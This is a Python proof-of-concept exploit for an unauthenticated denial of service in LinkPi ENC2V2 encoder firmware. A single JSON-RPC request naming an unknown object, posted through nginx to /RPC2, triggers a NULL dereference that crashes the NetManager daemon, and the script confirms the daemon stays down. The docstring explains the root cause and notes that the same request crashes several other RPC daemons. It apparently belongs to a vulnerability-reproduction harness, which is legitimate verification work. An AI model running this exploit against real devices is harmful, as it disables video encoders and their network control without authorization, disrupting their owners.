#!/usr/bin/env python3
"""VULN-jsonrpc-null-deref-dos - LinkPi ENC2V2 20260930 unauthenticated NULL pointer
dereference in the vendor JSON-RPC server (libLinkBase JsonRPCServer::call),
reachable through the nginx reverse proxies on port 80 (/RPC .. /RPC9).

Chain (ENC2V2 / HI3531DV200):
    POST /RPC2  ->  nginx web.conf: location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }
                ->  /link/bin/NetManager (vendor JSON-RPC daemon, libLinkBase JsonRPCServer)

    This firmware has no /link/bin/Monitor (app.sh mk_mon_monitor returns empty for
    chip HI3531DV200), so nginx /RPC6 (127.0.0.1:7020) has no backend and answers 502.
    NetManager (/RPC2) is the RPC daemon of this model; the same libLinkBase
    JsonRPCServer::call() implementation backs it (and PortCtrl /RPC3, PTZ /RPC5,
    OLED /RPC7 - all four crash on the same request, verified separately).

    JsonRPCServer::call(QString method, QList<QVariant> params)  [libLinkBase]
      splits "object.function" on the first '.', looks the object name up in its
      QMap<QString,QObject*>.  When the object is NOT found it inserts a map node
      with a NULL QObject* and then dereferences it (ldr r0,[sp,#..]; ldr r3,[r0])
      -> SIGSEGV.  A registered object (e.g. "net.getState" on NetManager) with an
      unknown function does NOT crash: call() only NULL-derefs on an unknown object.

PoC logic (all through the nginx front-end, no authentication anywhere):
  1. control : POST /RPC2 method "net.getState" (registered object)
               -> HTTP 200 and a JSON-RPC result object  (daemon alive, dispatch works)
     (retries until the daemon is up, so the PoC is not a race against startup)
  2. control : GET /dashboard.php -> 302 to /login.php (web UI has a session gate)
  3. trigger : POST /RPC2 method "<unknown object>.no_such_method"
               -> the in-process NULL deref crashes /link/bin/NetManager;
                  nginx answers 502 Bad Gateway for the dying request
  4. verify  : repeat step 1 -> still 502 (the daemon does not come back by itself)
  5. control : GET /dashboard.php -> still 302 (nginx + php-fpm are unaffected:
               the crash is specific to the JSON-RPC daemon)

REPRO_NONCE is sent as X-Repro-Nonce on every request, so the capture contains it.

Hard contract (repro-verify.sh):
  - last line: REPRO_VERDICT: PASS|FAIL|UNVERIFIED <evidence>
  - exit 0 PASS / 1 FAIL / 4 UNVERIFIED
"""
import argparse
import json
import os
import secrets
import sys
import time
import traceback
import urllib.error
import urllib.request


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), _NoRedirect())
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    if nonce() and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", nonce())
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            body = e.read().decode("utf-8", "replace")
        except Exception:
            body = ""
        return e.code, dict(e.headers or {}), body
    except Exception as e:
        return 0, {}, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS missing evidence text"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def jsonrpc(base, rpc_path, method, params):
    payload = json.dumps({"id": 1, "jsonrpc": "2.0", "method": method, "params": params}).encode("utf-8")
    st, hdrs, body = http_request(base + rpc_path, method="POST",
                                  headers={"Content-Type": "application/json"}, data=payload)
    obj = None
    try:
        obj = json.loads(body)
    except Exception:
        pass
    return st, body, obj


def probe_alive(base, rpc_path, method, timeout=6.0):
    """Baseline request: a known object ("net") with an unknown function must NOT crash
    (call() only NULL-derefs when the *object* is unknown).  Returns (ok, st, body)."""
    deadline = time.time() + timeout
    st, body = 0, ""
    while time.time() < deadline:
        st, body, obj = jsonrpc(base, rpc_path, method, [])
        if st == 200 and isinstance(obj, dict) and "result" in obj and "error" not in obj:
            return True, st, body
        time.sleep(0.2)
    return False, st, body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--rpc-path", default="/RPC2",
                    help="nginx location to use (default /RPC2 -> 127.0.0.1:6002 NetManager)")
    ap.add_argument("--baseline-method", default="net.getState",
                    help="registered JSON-RPC object.function used as the alive baseline (default net.getState)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if port is None and args.target.count(":") == 1 and not args.target.startswith("http"):
        host, p = args.target.rsplit(":", 1)
        port = int(p)
    if args.target.startswith("http"):
        rest = args.target.split("://", 1)[1].rstrip("/")
        if ":" in rest and port is None:
            host, p = rest.rsplit(":", 1)
            port = int(p)
        elif port is None:
            host = rest
            port = 80
        else:
            host = rest.split(":")[0]
    base = "http://%s:%d" % (host, port)
    print("target=%s port=%s rpc=%s nonce=%s" % (host, port, args.rpc_path, nonce() or "<unset>"))

    checks = Checks()
    evidence_parts = []

    # 1. baseline: JSON-RPC daemon behind the nginx reverse proxy answers
    alive, st, body = probe_alive(base, args.rpc_path, args.baseline_method)
    if not alive:
        finish("UNVERIFIED",
               "RPC backend behind %s is not running (HTTP %s); start the vendor daemon "
               "(e.g. docker exec -d <container> ... /link/bin/NetManager) and retry" % (args.rpc_path, st))
    checks.add("baseline: POST %s %s -> HTTP 200 JSON-RPC result (daemon alive)" % (args.rpc_path, args.baseline_method),
               True, "HTTP %s body[:100]=%r" % (st, body[:100]))
    evidence_parts.append("baseline %s %s -> HTTP %d" % (args.rpc_path, args.baseline_method, st))

    # 2. control: the web UI is session gated (unauthenticated request is rejected)
    st_w, hdrs_w, _ = http_request(base + "/dashboard.php")
    loc = hdrs_w.get("Location") or hdrs_w.get("location") or ""
    checks.add("control: GET /dashboard.php -> 302 login.php (UI is session gated)",
               st_w in (301, 302, 303, 307) and "login.php" in loc,
               "HTTP %s Location=%r" % (st_w, loc))

    # 3. trigger: unknown object name -> JsonRPCServer::call() NULL dereference
    bad_obj = "rpcz_%s" % secrets.token_hex(4)
    bad_method = bad_obj + ".no_such_method"
    st_c, body_c, _ = jsonrpc(base, args.rpc_path, bad_method, [])
    checks.add("trigger: POST %s method %s -> backend gone (HTTP 502)" % (args.rpc_path, bad_method),
               st_c == 502, "HTTP %s body[:100]=%r" % (st_c, body_c[:100]))
    evidence_parts.append("POST %s %s -> HTTP %d" % (args.rpc_path, bad_method, st_c))

    # 4. verify the daemon stays dead (no spontaneous recovery)
    st_a, body_a, _ = jsonrpc(base, args.rpc_path, args.baseline_method, [])
    checks.add("verify: repeat %s after trigger -> still 502 (daemon crashed)" % args.baseline_method,
               st_a == 502, "HTTP %s body[:100]=%r" % (st_a, body_a[:100]))
    evidence_parts.append("recheck %s %s -> HTTP %d" % (args.rpc_path, args.baseline_method, st_a))

    # 5. control: nginx + php-fpm still serve the web UI -> only the RPC daemon died
    st_w2, hdrs_w2, _ = http_request(base + "/dashboard.php")
    loc2 = hdrs_w2.get("Location") or hdrs_w2.get("location") or ""
    checks.add("control: GET /dashboard.php after trigger -> still 302 (web tier unaffected)",
               st_w2 in (301, 302, 303, 307) and "login.php" in loc2,
               "HTTP %s Location=%r" % (st_w2, loc2))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    if checks.all_ok:
        finish("PASS", "; ".join(evidence_parts) +
               "; /dashboard.php 302 before and after (nginx/php-fpm unaffected)")
    else:
        failed = [i["name"] for i in checks.items if not i["ok"]]
        finish("FAIL", "failed checks: " + "; ".join(failed))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC exception: %s: %s" % (type(e).__name__, e))
